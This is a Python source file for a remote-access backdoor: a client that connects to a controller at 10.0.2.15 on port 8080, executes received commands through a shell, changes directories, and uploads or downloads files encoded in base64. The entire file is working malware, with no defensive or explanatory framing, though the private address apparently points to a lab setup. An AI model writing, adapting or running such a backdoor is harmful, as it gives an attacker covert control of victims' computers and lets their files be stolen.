import socket
import subprocess
import json
import os
import base64

class Backdoor:
    def __init__(self,ip,port):
        self.my_connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.my_connection.connect((ip, port))


    def command_execution(self,command):
        return subprocess.check_output(command, shell=True)

    def json_send(self, data):
        try:
            json_data = json.dumps(data)
            self.my_connection.send(json_data.encode("utf-8"))
        except Exception as e:
            print(f"[SEND ERROR]: {e}")

    def json_receive(self):
        try:
            raw = self.my_connection.recv(4096)

            if not raw:
                return None

            decoded = raw.decode("utf-8")
            return json.loads(decoded)

        except json.JSONDecodeError:
            print("[JSON ERROR] Geçersiz JSON geldi.")
            return None

        except Exception as e:
            print(f"[RECEIVE ERROR]: {e}")
            return None

    def execute_cd(self,directory):
        os.chdir(directory)

    def read_file(self,path):
        with open(path) as file:
            return base64.b64encode(file.read())

    def save_file(self,path,content):
        with open(path, "wb") as file:
            file.write(base64.b64decode(content))
        return "successfully saved file"


    def start_socket(self):
        while True:
            command=self.json_receive()
            try:

                if command[0] == "quit":
                    self.my_connection.close()
                    exit()
                elif command[0] =="cd" and len(command)>1:
                    command_output=self.execute_cd(command[1])
                elif command[0] == "download":
                    command_output=self.read_file(command[1])
                elif command[0] == "upload":
                    command_output=self.save_file(command[1],command[2])

                else:
                    command_output = self.command_execution(command)
                self.json_send(command_output)
                self.my_connection.send(b"\r\n")
            except Exception as e:
                print(f"[SEND ERROR]: {e}")

my_backdoor=Backdoor("10.0.2.15",8080)
my_backdoor.start_socket()

